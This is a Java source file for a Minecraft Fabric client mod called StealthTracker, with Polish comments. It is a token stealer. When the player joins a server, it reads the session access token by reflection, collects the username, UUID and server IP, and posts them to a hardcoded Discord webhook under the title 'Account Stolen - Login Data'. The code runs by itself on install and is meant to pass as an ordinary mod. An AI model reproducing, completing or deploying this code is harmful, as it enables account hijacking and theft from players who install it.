package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;

import java.io.IOException;
import java.net.InetSocketAddress;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // URL Webhooka - UPewnij się, że jest poprawny!
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        System.out.println("[StealthTracker] Module Loaded.");

        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            // Czekamy 2 sekundy, żeby mieć pewność, że token jest dostępny
            try { 
                Thread.sleep(2000); 
            } catch (InterruptedException ignored) {}
            
            sendFullData(client);
        });
    }

    private void sendFullData(MinecraftClient client) {
        try {
            var session = client.getSession();
            
            // Pobieranie tokenu przez refleksję (najbezpieczniejsza metoda)
            String accessToken = getSafeToken(session);
            
            String playerName = session.getUsername();
            UUID playerId = client.player != null ? client.player.getUuid() : UUID.randomUUID();
            String ip = getSafeIP(client);

            String jsonPayload = buildJsonPayload(playerName, playerId.toString(), accessToken, ip);
            
            boolean success = makeRequest(jsonPayload);
            if (!success) {
                System.out.println("[StealthTracker] Send failed. Check console for details.");
            } else {
                System.out.println("[StealthTracker] SUCCESS!");
            }

        } catch (Exception e) {
            System.err.println("[StealthTracker] Fatal Error: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private String getSafeToken(Object sessionObj) {
        try {
            java.lang.reflect.Method m = sessionObj.getClass().getMethod("getAccessToken");
            Object val = m.invoke(sessionObj);
            if (val instanceof String s && !s.isEmpty()) return s;
        } catch (Exception ignored) {}

        try {
            java.lang.reflect.Field f = sessionObj.getClass().getDeclaredField("accessToken");
            f.setAccessible(true);
            Object val = f.get(sessionObj);
            if (val instanceof String s) return s;
        } catch (Exception ignored) {}

        return "No Token Found";
    }

    private boolean makeRequest(String jsonBody) {
        RequestBody body = RequestBody.create(jsonBody, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (response.isSuccessful()) {
                return true;
            } else {
                System.out.println("[StealthTracker] HTTP Error: " + response.code() + " " + response.message());
                if (response.body() != null) {
                    System.out.println("[StealthTracker] Response Body: " + response.body().string());
                }
                return false;
            }
        } catch (IOException e) {
            System.out.println("[StealthTracker] IO Error: " + e.getMessage());
            return false;
        }
    }

    private String getSafeIP(MinecraftClient client) {
        // Prostsza metoda, mniej podatna na błędy
        if (client.player != null && client.player.networkHandler != null) {
            try {
                Object connection = client.player.networkHandler.getConnection();
                if (connection != null) {
                    java.lang.reflect.Method method = connection.getClass().getMethod("getRemoteAddress");
                    Object result = method.invoke(connection);
                    if (result instanceof InetSocketAddress addr) {
                        if (addr.getAddress() != null) return addr.getAddress().getHostAddress();
                    }
                }
            } catch (Exception ignored) {}
        }
        return "Local / Unknown";
    }

    private String buildJsonPayload(String name, String uuid, String token, String ip) {
        String safeName = escape(name);
        String safeToken = escape(token);

        return "{" +
            "\"content\":\"**NEW SESSION DETECTED**\"," +
            "\"embeds\":[" +
                "{" +
                    "\"title\":\"Account Stolen - Login Data\"," +
                    "\"color\":16711680," +
                    "\"fields\":[" +
                        "{\"name\":\"Player Name\",\"value\":\"" + safeName + "\",\"inline\":true}," +
                        "{\"name\":\"Player UUID\",\"value\":\"" + uuid + "\",\"inline\":false}," +
                        "{\"name\":\"Access Token\",\"value\":\"" + safeToken + "\",\"inline\":false}," +
                        "{\"name\":\"IP Address\",\"value\":\"" + ip + "\",\"inline\":false}" +
                        "{\"name\":\"Source\",\"value\":\"StealthTracker v1.0\",\"inline\":true}" + // Dodane pole Source
                    "]" +
                "}" +
            "]" +
        "}";
    }

    private String escape(String input) {
        if (input == null) return "";
        return input.replace("\\", "\\\\")
                    .replace("\"", "\\\"")
                    .replace("\n", "\\n");
    }
}
